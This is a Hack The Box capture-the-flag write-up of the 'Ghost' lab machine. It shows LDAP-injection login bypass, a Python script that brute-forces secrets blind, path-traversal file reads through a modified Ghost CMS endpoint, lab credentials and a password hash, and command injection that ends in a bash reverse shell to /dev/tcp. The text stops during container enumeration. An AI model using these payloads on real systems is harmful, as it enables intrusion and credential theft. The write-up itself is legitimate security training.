---
title: "Hack The Box - Ghost"
date: 2026-07-20 07:25:00 +0530
categories:
  - HackTheBox
  - Machines
tags:
  - Insane
  - active-directory
  - ghost-cms
  - ldap-injection
  - saml
  - golden-saml
  - adfs
  - mssql
  - linked-servers
  - golden-ticket
  - Intro-to-Zephyr
---
# User
## Recon

```zsh
Nmap scan report for 10.129.245.95
Host is up (0.29s latency).
Not shown: 65508 filtered tcp ports (no-response)
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-07-13 22:22:26Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: ghost.htb, Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=DC01.ghost.htb
| Subject Alternative Name: DNS:DC01.ghost.htb, DNS:ghost.htb
| Not valid before: 2024-06-19T15:45:56
|_Not valid after:  2124-06-19T15:55:55
443/tcp   open  https?
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: ghost.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.ghost.htb
| Subject Alternative Name: DNS:DC01.ghost.htb, DNS:ghost.htb
| Not valid before: 2024-06-19T15:45:56
|_Not valid after:  2124-06-19T15:55:55
|_ssl-date: TLS randomness does not represent time
1433/tcp  open  ms-sql-s      Microsoft SQL Server 2022 16.00.1000.00; RTM
| ms-sql-info: 
|   10.129.245.95:1433: 
|     Version: 
|       name: Microsoft SQL Server 2022 RTM
|       number: 16.00.1000.00
|       Product: Microsoft SQL Server 2022
|       Service pack level: RTM
|       Post-SP patches applied: false
|_    TCP port: 1433
| ssl-cert: Subject: commonName=SSL_Self_Signed_Fallback
| Not valid before: 2026-07-13T14:59:37
|_Not valid after:  2056-07-13T14:59:37
|_ssl-date: 2026-07-13T22:23:59+00:00; +5m40s from scanner time.
| ms-sql-ntlm-info: 
|   10.129.245.95:1433: 
|     Target_Name: GHOST
|     NetBIOS_Domain_Name: GHOST
|     NetBIOS_Computer_Name: DC01
|     DNS_Domain_Name: ghost.htb
|     DNS_Computer_Name: DC01.ghost.htb
|     DNS_Tree_Name: ghost.htb
|_    Product_Version: 10.0.20348
2179/tcp  open  vmrdp?
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: ghost.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.ghost.htb
| Subject Alternative Name: DNS:DC01.ghost.htb, DNS:ghost.htb
| Not valid before: 2024-06-19T15:45:56
|_Not valid after:  2124-06-19T15:55:55
|_ssl-date: TLS randomness does not represent time
3269/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: ghost.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.ghost.htb
| Subject Alternative Name: DNS:DC01.ghost.htb, DNS:ghost.htb
| Not valid before: 2024-06-19T15:45:56
|_Not valid after:  2124-06-19T15:55:55
|_ssl-date: TLS randomness does not represent time
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info: 
|   Target_Name: GHOST
|   NetBIOS_Domain_Name: GHOST
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: ghost.htb
|   DNS_Computer_Name: DC01.ghost.htb
|   DNS_Tree_Name: ghost.htb
|   Product_Version: 10.0.20348
|_  System_Time: 2026-07-13T22:23:19+00:00
|_ssl-date: 2026-07-13T22:23:59+00:00; +5m40s from scanner time.
| ssl-cert: Subject: commonName=DC01.ghost.htb
| Not valid before: 2026-07-12T14:56:49
|_Not valid after:  2027-01-11T14:56:49
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
8008/tcp  open  http          nginx 1.18.0 (Ubuntu)
|_http-server-header: nginx/1.18.0 (Ubuntu)
|_http-title: Ghost
| http-robots.txt: 5 disallowed entries 
|_/ghost/ /p/ /email/ /r/ /webmentions/receive/
|_http-generator: Ghost 5.78
8443/tcp  open  ssl/http      nginx 1.18.0 (Ubuntu)
|_ssl-date: TLS randomness does not represent time
| tls-alpn: 
|_  http/1.1
| ssl-cert: Subject: commonName=core.ghost.htb
| Subject Alternative Name: DNS:core.ghost.htb
| Not valid before: 2024-06-18T15:14:02
|_Not valid after:  2124-05-25T15:14:02
|_http-server-header: nginx/1.18.0 (Ubuntu)
| http-title: Ghost Core
|_Requested resource was /login
| tls-nextprotoneg: 
|_  http/1.1
9389/tcp  open  mc-nmf        .NET Message Framing
49443/tcp open  unknown
49664/tcp open  msrpc         Microsoft Windows RPC
49671/tcp open  msrpc         Microsoft Windows RPC
49675/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49990/tcp open  msrpc         Microsoft Windows RPC
51094/tcp open  msrpc         Microsoft Windows RPC
61042/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: DC01; OSs: Windows, Linux; CPE: cpe:/o:microsoft:windows, cpe:/o:linux:linux_kernel

Host script results:
| smb2-time: 
|   date: 2026-07-13T22:23:24
|_  start_date: N/A
|_clock-skew: mean: 5m39s, deviation: 0s, median: 5m39s
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 149.95 seconds
```

nothing much with smb and ldap

```zsh
❯ nxc smb ghost.htb -u 'guest' -p '' --shares
SMB         10.129.245.95   445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:ghost.htb) (signing:True) (SMBv1:False) (Null Auth:True)
SMB         10.129.245.95   445    DC01             [-] ghost.htb\guest: STATUS_ACCOUNT_DISABLED
❯ nxc smb ghost.htb -u '' -p '' --shares
SMB         10.129.245.95   445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:ghost.htb) (signing:True) (SMBv1:False) (Null Auth:True)
SMB         10.129.245.95   445    DC01             [+] ghost.htb\:
SMB         10.129.245.95   445    DC01             [-] Error enumerating shares: STATUS_ACCESS_DENIED
❯ nxc ldap ghost.htb
LDAP        10.129.245.95   389    DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:ghost.htb) (signing:None) (channel binding:Never)
❯ nxc ldap ghost.htb --users
LDAP        10.129.245.95   389    DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:ghost.htb) (signing:None) (channel binding:Never)
LDAP        10.129.245.95   389    DC01             [-] Error in searchRequest -> operationsError: 000004DC: LdapErr: DSID-0C090C78, comment: In order to perform this operation a successful bind must be completed on the connection., data 0, v4f7c
```

trying zone transfer:

```zsh
❯ dig @10.129.245.95 ghost.htb AXFR

; <<>> DiG 9.20.24 <<>> @10.129.245.95 ghost.htb AXFR
; (1 server found)
;; global options: +cmd
; Transfer failed.


```

## Web Enumeration

port 80 gives us `404` Not Found
but we do have two other web ports and nmap already got us some interesting outputs on first look

```zsh
8008/tcp  open  http          nginx 1.18.0 (Ubuntu)
8443/tcp  open  ssl/http      nginx 1.18.0 (Ubuntu)
```

from robots.txt we have

```
Sitemap: http://ghost.htb/sitemap.xml
Disallow: /ghost/
Disallow: /p/
Disallow: /email/
Disallow: /r/
Disallow: /webmentions/receive/
```

all of them resulted in `404` except `http://ghost.htb:8008/ghost/`
the page source gives the following public config after url decode
```
<metaname="ghost-admin/config/environment"content="{"modulePrefix":"ghost-admin","environment":"production","cdnUrl":"","editorUrl":"","rootURL":"","locationType":"trailing-hash","EmberENV":{"FEATURES":{},"EXTEND_PROTOTYPES":{"Date":false,"Array":true,"String":true,"Function":false},"_APPLICATION_TEMPLATE_WRAPPER":false,"_JQUERY_INTEGRATION":true,"_TEMPLATE_ONLY_GLIMMER_COMPONENTS":true},"APP":{"version":"5.78","name":"ghost-admin"},"ember-simple-auth":{},"ember-websockets":{"socketIO":true},"@sentry/ember":{"disablePerformance":true,"sentry":{}},"ember-cli-mirage":{"usingProxy":false,"useDefaultPassthroughs":true},"exportApplicationGlobal":false,"ember-load":{"loadingIndicatorClass":"ember-load-indicator"},"editorFilename":"koenig-lexical.umd.js","editorHash":"a9a58f16a8","adminXDemoFilename":"admin-x-demo.js","adminXDemoHash":"33d2c60ad0","adminXSettingsFilename":"admin-x-settings.js","adminXSettingsHash":"d07813452e"}"/>
```

on the root dir `/` we have a blog type page which also has a search option which makes GET request to the following URL

`http://ghost.htb/ghost/api/content/posts/?key=37395e9e872be56438c83aaca6&limit=10000&fields=id,slug,title,excerpt,url,updated_at,visibility&order=updated_at%20DESC`

and blog url `http://ghost.htb:8008/embarking-on-the-supernatural-journey-welcome-to-ghost/` , author is `Kathryn Holland` adding it to our users.txt as `Kathryn.Holland`

Further enumeration, on port 8443, root dir `/` redirects us to `/login` clicking the `Login using AD Federation` button redirects us to `https://federation.ghost.htb/`'s page which we can first add in our `/etc/hosts`

after url decode it becomes a bit readable : 

```
https://federation.ghost.htb/adfs/ls/?SAMLRequest=nVPBbqMwEP0V5HuAEEMiK6TKksNG6rYooXvopXLtoUECm/UMbfbvV5DQ5tDNIVe/mTdv3jwv745N7b2Dw8qalE39kN2tliibuhXrjg5mB386QPKOTW1QDEDKOmeElVihMLIBFKTEfv3rXkR+KFpnySpbM2+7SdlLOIUknim+mMflLOEQaR3NdSw5DxdxrDXwMCl5qZn3exQR+SHztogdbA2SNJSyKIySSTifTGdFFAkeCz734yR8Zl5+HvejMroyb9e1vZ6KUPwsinySP+4L5m0AqTKShtEHohZFEJSgwQ1v/tvBIvkHeg2kLjGoMWDeGhFcj2bWYNeA24N7rxQ87e6/OJR18NUtFpzPThS9iUFrkXaArTUI7OS4GHZ2F1Zf30aOKtjqysxlcME9nvZBNrDd5Lau1N9bTruua/uROZAEKSPXAQtG6nNgQA/xyawhON4Un8w2rXQV9neBo1Q02nRJnNUScQflLaZdLVNC9dSAIpeIH9bpPmmgCHThpMHWOjpb+52e1Qn7jx2f6OUXW/0D&SigAlg=http://www.w3.org/2001/04/xmldsig-more#rsa-sha256&Signature=TuMFatDdMBvV/9pDVbtr6omB+Ynok/qI684gsb5gdpc+iUXWCcHlfJHwQZAznyjQ5wq4txL3CYGLMzz4YUHzBEWGYzSTL8NnQCdMV/t+gaTPQfDYNgoaaX7v4gpDNJ2rCHRp43/ieDcllzD3AW2jOZZeW9C/e0l8pwwmh5pT05zmHzO6l954C3GWQiGgLMvALb9X0xdPjxf2OmblDXU5JizASSJ9ORFJRQ3R9vqWpKoIjpSqc7afZAEsX42t4GJgaDGwNPSj7psBbhrcWEMi8Wg/VqAXczOZmgQRVViNwiF2r9VC+OLuqDwOjgr74C9tBpKcd6XVlN/8WTXHLGqX5Q==
```

the page requires login credentials
it looks like `SigAlg` parameter has encrypted values in rsa-sha256, which doesn't give us much info but the `n` parameter has value which can be decoded from base64 and then raw inflate, using cyberchef

then using xml beautify

```xml
<?xml version="1.0"?>
<samlp:AuthnRequest
	xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol" ID="_01e653c4875f364e2dd27d5a440855dde406f4fd" Version="2.0" IssueInstant="2026-07-13T22:45:47.560Z" ProtocolBinding="urn:oasis:names:tc:SAML:2.0:bindings:HTTP-POST" Destination="https://federation.ghost.htb/adfs/ls/" AssertionConsumerServiceURL="https://core.ghost.htb:8443/adfs/saml/postResponse">
	<saml:Issuer
		xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion">https://core.ghost.htb:8443
	</saml:Issuer>
	<samlp:NameIDPolicy
		xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol" AllowCreate="true"/>
		<samlp:RequestedAuthnContext
			xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol" Comparison="exact">
			<saml:AuthnContextClassRef
				xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion">urn:oasis:names:tc:SAML:2.0:ac:classes:PasswordProtectedTransport
			</saml:AuthnContextClassRef>
		</samlp:RequestedAuthnContext>
	</samlp:AuthnRequest>
```

we can add another subdomain `core.ghost.htb` in our `/etc/hosts`
Now doing `vhost` enumeration on all ports 80,8008,8443,5985

`8443`, `80` -> no result
`8008` -> 
```zsh
intranet.ghost.htb:8008 Status: 307 [Size: 3968] [--> /login]
gitea.ghost.htb:8008 Status: 200 [Size: 13651]
```

gitea page gives us two users
`http://gitea.ghost.htb:8008/cassandra.shelton`
`http://gitea.ghost.htb:8008/gitea_temp_principal`

```zsh
❯ kerbrute userenum -d ghost.htb --dc ghost.htb users.txt

    __             __               __
   / /_____  _____/ /_  _______  __/ /____
  / //_/ _ \/ ___/ __ \/ ___/ / / / __/ _ \
 / ,< /  __/ /  / /_/ / /  / /_/ / /_/  __/
/_/|_|\___/_/  /_.___/_/   \__,_/\__/\___/

Version: dev (n/a) - 07/14/26 - Ronnie Flathers @ropnop

2026/07/14 05:08:48 >  Using KDC(s):
2026/07/14 05:08:48 >  	ghost.htb:88

2026/07/14 05:08:48 >  [+] VALID USERNAME:	 cassandra.shelton@ghost.htb
2026/07/14 05:08:48 >  [+] VALID USERNAME:	 gitea_temp_principal@ghost.htb
2026/07/14 05:08:48 >  [+] VALID USERNAME:	 Kathryn.Holland@ghost.htb
2026/07/14 05:08:48 >  Done! Tested 3 usernames (3 valid) in 0.359 seconds
```

valid users

```zsh
❯ GetNPUsers.py ghost.htb/ -dc-ip 10.129.245.95 -usersfile users.txt -no-pass -request
Impacket v0.14.0.dev0+20260619.174856.9a5621d4 - Copyright Fortra, LLC and its affiliated companies

[-] User cassandra.shelton doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User gitea_temp_principal doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User Kathryn.Holland doesn't have UF_DONT_REQUIRE_PREAUTH set

```

enumeration on ADFS

`https://federation.ghost.htb/adfs/services/trust/mex`
`https://federation.ghost.htb/FederationMetadata/2007-06/FederationMetadata.xml`
port 49443 is ADFS certificate-authentication endpoint

but nothing interesting there yet

## LDAP Injection on Intranet

`http://intranet.ghost.htb:8008/` hosts a `/login` page where we can use `kathryn.holland` username, on trying LDAP injection attacks we can bypass the login portal by using `*` as the password for the user `kathryn.holland` since the portal is using LDAP username and secret

in profile we see they are member of `sysadmin`

we can also read the news

```
Git Migration

We are currently migrating Gitea to Bitbucket.  
Domain logins to Gitea have been disabled.  
You can only login with the `gitea_temp_principal` account and its corresponding intranet token as password.  
We can't post the password here for security reasons, but:  
**For IT**: Ask sysadmins for the password.  
**For sysadmins**: Look in LDAP for the attribute. You can also test the credentials by logging in to intranet.

New Intranet Portal

We are in the process of migrating to the new intranet portal (this one).  
Until then, you have to use a secret token instead of your domain password.  
We apologize for the inconvenience!
```

we also have a bunch of users

|Username|Full Name|Member of|
|---|---|---|
|kathryn.holland|Kathryn Holland|sysadmin|
|cassandra.shelton|Cassandra Shelton|sysadmin|
|robert.steeves|Robert Steeves|sysadmin|
|florence.ramirez|Florence Ramirez|IT|
|justin.bradley|Justin Bradley|IT, Remote Management Users|
|arthur.boyd|Arthur Boyd|IT|
|beth.clark|Beth Clark|HR|
|charles.gray|Charles Gray|HR|
|jason.taylor|Jason Taylor|HR|
|intranet_principal|Intranet Principal|principal|
|gitea_temp_principal|Gitea_Temp Principal|principal|

```zsh
❯ cat users.txt
arthur.boyd
beth.clark
cassandra.shelton
charles.gray
florence.ramirez
gitea_temp_principal
intranet_principal
jason.taylor
justin.bradley
kathryn.holland
robert.steeves
```

## Blind Bruteforce via LDAP Injection

another user from Forums `Kristen Rose` but kerbrute says invalid user
now since the injection attack works in login portal with `*` we can test each user we have and try a blind bruteforce attack for example
if `kathryn.holland`'s password is `xyz` then the portal allows us to login works in the following way

invalid credentials
username: `kathryn.holland`
secret: `a*`

valid credentials
username: `kathryn.holland`
secret: `x*`

then using a simple bruteforce python script to find the secret of user

```python
❯ cat bruteforce.py
import requests
import string

url = "http://intranet.ghost.htb:8008/login"
chars = string.ascii_letters + string.digits + "_-{}!@#$."

for user in open("users.txt"):
    user = user.strip()
    if not user:
        continue

    secret = ""

    while True:
        for c in chars:
            r = requests.post(
                url,
                headers={
                    "Accept": "text/x-component",
                    "Next-Action": "c471eb076ccac91d6f828b671795550fd5925940",
                    "Origin": url,
                },
                files={
                    "1_ldap-username": (None, user),
                    "1_ldap-secret": (None, secret + c + "*"),
                    "0": (None, '[{},"$K1"]'),
                },
                allow_redirects=False,
            )

            if r.status_code == 303:
                secret += c
                print(f"\r{user}: {secret}", end="", flush=True)
                break
        else:
            print(f"\n[+] {user}: {secret}")
            break
```

using this I can bruteforce the password of all users

```zsh
❯ python3 bruteforce.py
arthur.boyd: lhhx3kylwqdjxjqp
[+] arthur.boyd: lhhx3kylwqdjxjqp
beth.clark: qdcskgpdhyb4jfv6
[+] beth.clark: qdcskgpdhyb4jfv6
cassandra.shelton: zdjx9fh57cbc4xcr
[+] cassandra.shelton: zdjx9fh57cbc4xcr
```

we can bruteforce for all users but since we have to login on gitea I will get the password of only the users we found on gitea which are `cassandra.shelton` , and `gitea_temp_principal` also the news points to the gitea temp user

`[+] gitea_temp_principal: szrr8kpc3z6onlqf`

## Gitea Access

now logging in with the credentials on gitea we find ourself with a lot more access than before

we have two repos:

* `ghost-dev / blog` (Private)
* `ghost-dev / intranet` (Private)

ghost blog talks about how it uses ghost cms and has new feature which implements new connection to intranet
there are only a few files on this repo like the `posts-public.js` and docker files
I search on github for ghost cms and compared the `posts-public.js` file
`https://github.com/TryGhost/Ghost/blob/main/ghost/core/core/server/api/endpoints/posts-public.js`

now doing a diff on both original ghost cms posts-public.js and the blog's posts-public.js, here is the interesting part of the output

```js
❯ git diff posts-public.js intranet/blog/posts-public.js

[snip]

-        query(frame) {
+        async query(frame) {
             const options = {
                 ...frame.options,
-                mongoTransformer: rejectContentApiRestrictedFieldsTransformer
+                mongoTransformer: rejectPrivateFieldsTransformer
             };
-            return postsService.browsePosts(options);
+            const posts = await postsService.browsePosts(options);
+            const extra = frame.original.query?.extra;
+            if (extra) {
+                const fs = require("fs");
+                if (fs.existsSync(extra)) {
+                    const fileContent = fs.readFileSync("/var/lib/ghost/extra/" + extra, { encoding: "utf8" });
+                    posts.meta.extra = { [extra]: fileContent };
+                }
+            }
+            return posts;
         }
     },

[snip]

```

## LFI via Ghost CMS

we can just read files using `extra` parameter, and not just the files of that folder but we can traverse through the file-system and read all the files

we have the url which we were not able to access before `http://ghost.htb/ghost/api/content/posts/` since backend is running on port 8008
but now we can access it

```zsh
❯ curl -s 'http://ghost.htb:8008/ghost/api/content/posts/?key=37395e9e872be56438c83aaca6' | jq .
{

[snip]

  "meta": {
    "pagination": {
      "page": 1,
      "limit": 15,
      "pages": 1,
      "total": 1,
      "next": null,
      "prev": null
    }
  }
}

```

lets run it with `extra` parameter

```zsh
❯ curl -s 'http://ghost.htb:8008/ghost/api/content/posts/?key=37395e9e872be56438c83aaca6&extra=../../../../etc/passwd' | jq .
{

[snip]

  "meta": {
    "pagination": {
      "page": 1,
      "limit": 15,
      "pages": 1,
      "total": 1,
      "next": null,
      "prev": null
    },
    "extra": {
      "../../../../etc/passwd": "root:x:0:0:root:/root:/bin/ash\nbin:x:1:1:bin:/bin:/sbin/nologin\ndaemon:x:2:2:daemon:/sbin:/sbin/nologin\nadm:x:3:4:adm:/var/adm:/sbin/nologin\nlp:x:4:7:lp:/var/spool/lpd:/sbin/nologin\nsync:x:5:0:sync:/sbin:/bin/sync\nshutdown:x:6:0:shutdown:/sbin:/sbin/shutdown\nhalt:x:7:0:halt:/sbin:/sbin/halt\nmail:x:8:12:mail:/var/mail:/sbin/nologin\nnews:x:9:13:news:/usr/lib/news:/sbin/nologin\nuucp:x:10:14:uucp:/var/spool/uucppublic:/sbin/nologin\noperator:x:11:0:operator:/root:/sbin/nologin\nman:x:13:15:man:/usr/man:/sbin/nologin\npostmaster:x:14:12:postmaster:/var/mail:/sbin/nologin\ncron:x:16:16:cron:/var/spool/cron:/sbin/nologin\nftp:x:21:21::/var/lib/ftp:/sbin/nologin\nsshd:x:22:22:sshd:/dev/null:/sbin/nologin\nat:x:25:25:at:/var/spool/cron/atjobs:/sbin/nologin\nsquid:x:31:31:Squid:/var/cache/squid:/sbin/nologin\nxfs:x:33:33:X Font Server:/etc/X11/fs:/sbin/nologin\ngames:x:35:35:games:/usr/games:/sbin/nologin\ncyrus:x:85:12::/usr/cyrus:/sbin/nologin\nvpopmail:x:89:89::/var/vpopmail:/sbin/nologin\nntp:x:123:123:NTP:/var/empty:/sbin/nologin\nsmmsp:x:209:209:smmsp:/var/spool/mqueue:/sbin/nologin\nguest:x:405:100:guest:/dev/null:/sbin/nologin\nnobody:x:65534:65534:nobody:/:/sbin/nologin\nnode:x:1000:1000:Linux User,,,:/home/node:/bin/sh\n"
    }
  }
}
```

we have lfi now, trying basic enumeration we find nothing interesting but we can use `/proc/self/cmdline` to view the current process

```json
"extra": {
      "../../../../proc/self/cmdline": "node\u0000current/index.js\u0000"
    }
```

lets view the `index.js` file

```json
"extra": {
      "../../../../proc/self/cwd/current/index.js": "// Load New Relic\nif (process.env.PRO_ENV) {\n    require('newrelic');\n}\n\nrequire('./ghost');\n"
    }
```

it points to a ghost binary and environment variables

```json
"extra": {
      "../../../../proc/self/environ": "HOSTNAME=26ae7990f3dd\u0000database__debug=false\u0000YARN_VERSION=1.22.19\u0000PWD=/var/lib/ghost\u0000NODE_ENV=production\u0000database__connection__filename=content/data/ghost.db\u0000HOME=/home/node\u0000database__client=sqlite3\u0000url=http://ghost.htb\u0000DEV_INTRANET_KEY=!@yqr!X2kxmQ.@Xe\u0000database__useNullAsDefault=true\u0000GHOST_CONTENT=/var/lib/ghost/content\u0000SHLVL=0\u0000GHOST_CLI_VERSION=1.25.3\u0000GHOST_INSTALL=/var/lib/ghost\u0000PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin\u0000NODE_VERSION=18.19.0\u0000GHOST_VERSION=5.78.0\u0000"
    }
```

extracting env vars we find ourself with dev intranet key and db file path

```env
HOSTNAME=26ae7990f3dd
database__debug=false
YARN_VERSION=1.22.19
PWD=/var/lib/ghost
NODE_ENV=production
database__connection__filename=content/data/ghost.db
HOME=/home/node
database__client=sqlite3
url=http://ghost.htb
DEV_INTRANET_KEY=!@yqr!X2kxmQ.@Xe
database__useNullAsDefault=true
GHOST_CONTENT=/var/lib/ghost/content
SHLVL=0
GHOST_CLI_VERSION=1.25.3
GHOST_INSTALL=/var/lib/ghost
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
NODE_VERSION=18.19.0
GHOST_VERSION=5.78.0
```

since the db file is binary we will store our result in json file and clean it for usable db file

```zsh
❯ curl -s 'http://ghost.htb:8008/ghost/api/content/posts/?key=37395e9e872be56438c83aaca6&extra=../../../../proc/self/cwd/content/data/ghost.db' | jq -r '.meta.extra["../../../../proc/self/cwd/content/data/ghost.db"]' > ghost-db.db
```

using `sqlite3` in cli to interact with the db file we observe the database file is malformed due to the `utf-8` formatting
for quick check we can just use strings on the db file and check for interesting strings.

```
1Kathryn Hollandkathryn$2a$10$lSwOgij5ynSgNi0uwAhhQu7aV5IOnhwrYIKctWko7fAZ6h5Ci6j0.kathryn.holland@ghost.htb{"nightShift":true}activepublic2024-02-03 05:44:212024-02-01 23:54:4012024-02-03 05:44:261
        kathryn
?       kathryn.holland@ghost.htb
```

which tells us the hash of kathryn which we can crack using hashcat

```
User:  Kathryn Holland
Slug:  kathryn
Email: kathryn.holland@ghost.htb
Hash:  $2a$10$lSwOgij5ynSgNi0uwAhhQu7aV5IOnhwrYIKctWko7fAZ6h5Ci6j0.
```

but cracking it takes significantly longer , seems it isn't the intended way

## RCE via Command Injection

in `intranet/backend/src/api/dev/scan.rs` we have an vulnerable endpoint, 
since the code is

```rust
// Scans an url inside a blog post
// This will be called by the blog to ensure all URLs in posts are safe
#[post("/scan", format = "json", data = "<data>")]
pub fn scan(_guard: DevGuard, data: Json<ScanRequest>) -> Json<ScanResponse> {
    // currently intranet_url_check is not implemented,
    // but the route exists for future compatibility with the blog
    let result = Command::new("bash")
        .arg("-c")
        .arg(format!("intranet_url_check {}", data.url))
        .output();

    match result {
        Ok(output) => {
            Json(ScanResponse {
                is_safe: true,
                temp_command_success: true,
                temp_command_stdout: String::from_utf8(output.stdout).unwrap_or("".to_string()),
                temp_command_stderr: String::from_utf8(output.stderr).unwrap_or("".to_string()),
            })
        }
        Err(_) => Json(ScanResponse {
            is_safe: true,
            temp_command_success: false,
            temp_command_stdout: "".to_string(),
            temp_command_stderr: "".to_string(),
        })
    }
}
```

it uses `bash -c` in an unsafe way and we also have LFI from cms in extra parameter
but it talks about how it doesn't have the url parameter implemented
lets use the scan api route

```rust
#[launch]
fn rocket() -> _ {
    dotenv::dotenv().ok();

    let cors = rocket_cors::CorsOptions {
        allowed_origins: AllowedOrigins::all(),
        allowed_methods: vec![Method::Get, Method::Post].into_iter().map(From::from).collect(),
        allow_credentials: true,
        ..Default::default()
    }.to_cors().unwrap();

    rocket::build()
        .mount("/api", routes![
            api::login::login,
            api::news::get_news,
            api::users::get_users,
            api::me::get_me,
            api::forum::get_forum,
        ])
        .mount("/api-dev", routes![
            api::dev::scan::scan
        ])
        .attach(cors)
        .register("/", catchers![not_authorized])
}
```

we can observe the route mounted on `/api-dev`
so `http://intranet.ghost.htb:8008/api-dev/scan` is the endpoint but gives `404` until we use `content-type` header

```zsh
❯ curl -X POST 'http://intranet.ghost.htb:8008/api-dev/scan' -H "content-type: application/json"
null%
```

now lets try with url parameter since it parses `data.url()`
we get the same response

```zsh
❯ curl -X POST 'http://intranet.ghost.htb:8008/api-dev/scan' -H "content-type: application/json" --data '{"url":"a; whoami"}'
null%
```

if we read `dev.rs`

```rust
#[rocket::async_trait]
impl<'r> FromRequest<'r> for DevGuard {
    type Error = ();

    async fn from_request(request: &'r Request<'_>) -> Outcome<Self, Self::Error> {
        let key = request.headers().get_one("X-DEV-INTRANET-KEY");
        match key {
            Some(key) => {
                if key == std::env::var("DEV_INTRANET_KEY").unwrap() {
                    Outcome::Success(DevGuard {})
                } else {
                    Outcome::Error((Status::Unauthorized, ()))
                }
            },
            None => Outcome::Error((Status::Unauthorized, ()))
        }
    }
}
```

we observe it uses `X-DEV-INTRANET-KEY` header which we found in env
`DEV_INTRANET_KEY=!@yqr!X2kxmQ.@Xe`

```zsh
❯ curl -s -X POST 'http://intranet.ghost.htb:8008/api-dev/scan' -H 'content-type: application/json' -H 'X-DEV-INTRANET-KEY: !@yqr!X2kxmQ.@Xe' --data '{"url":"a"}' | jq .
{
  "is_safe": true,
  "temp_command_success": true,
  "temp_command_stdout": "",
  "temp_command_stderr": "bash: line 1: intranet_url_check: command not found\n"
}
❯ curl -s -X POST 'http://intranet.ghost.htb:8008/api-dev/scan' -H 'content-type: application/json' -H 'X-DEV-INTRANET-KEY: !@yqr!X2kxmQ.@Xe' --data '{"url":"a; id"}' | jq .
{
  "is_safe": true,
  "temp_command_success": true,
  "temp_command_stdout": "uid=0(root) gid=0(root) groups=0(root)\n",
  "temp_command_stderr": "bash: line 1: intranet_url_check: command not found\n"
}
```

so now we have root on the linux machine, lets setup a reverse shell and look further

terminal 1

```zsh
❯ curl -s -X POST 'http://intranet.ghost.htb:8008/api-dev/scan' -H 'content-type: application/json' -H 'X-DEV-INTRANET-KEY: !@yqr!X2kxmQ.@Xe' --data '{"url":"a;bash -i >& /dev/tcp/10.10.14.78/9000 0>&1"}' | jq .

```

terminal 2

```zsh
❯ rlwrap -cAr nc -lvnp 9000
Listening on 0.0.0.0 9000
Connection received on 10.129.152.87 49980
bash: cannot set terminal process group (1): Inappropriate ioctl for device
bash: no job control in this shell
root@36b733906694:/app# whoami
whoami
root
root@36b733906694:/app# id
id
uid=0(root) gid=0(root) groups=0(root)
root@36b733906694:/app#
```

we can observe `.dockerenv`

```bash
root@36b733906694:/# ls -la
ls -la
total 80
drwxr-xr-x   1 root root 4096 Jul 22  2024 .
drwxr-xr-x   1 root root 4096 Jul 22  2024 ..
-rwxr-xr-x   1 root root    0 Jul 22  2024 .dockerenv
drwxr-xr-x   1 root root 4096 Jul 18 21:23 app
lrwxrwxrwx   1 root root    7 Jul  1  2024 bin -> usr/bin
drwxr-xr-x   2 root root 4096 Mar 29  2024 boot
drwxr-xr-x   5 root root  340 Jul 18 21:01 dev
-rwxr-xr-x   1 root root  215 Jul 22  2024 docker-entrypoint.sh
drwxr-xr-x   1 root root 4096 Jul 22  2024 etc
drwxr-xr-x   2 root root 4096 Mar 29  2024 home
lrwxrwxrwx   1 root root    7 Jul  1  2024 lib -> usr/lib
lrwxrwxrwx   1 root root    9 Jul  1  2024 lib64 -> usr/lib64
drwxr-xr-x   2 root root 4096 Jul  1  2024 media
drwxr-xr-x   2 root root 4096 Jul  1  2024 mnt
drwxr-xr-x   2 root root 4096 Jul  1  2024 opt
dr-xr-xr-x 200 root root    0 Jul 18 21:01 proc
drwx------   1 root root 4096 Jul  5  2024 root
drwxr-xr-x   1 root root 4096 Jul  5  2024 run
lrwxrwxrwx   1 root root    8 Jul  1  2024 sbin -> usr/sbin
drwxr-xr-x   2 root root 4096 Jul  1  2024 srv
dr-xr-xr-x  13 root root    0 Jul 18 21:01 sys
drwxrwxrwt   1 root root 4096 Jul  5  2024 tmp
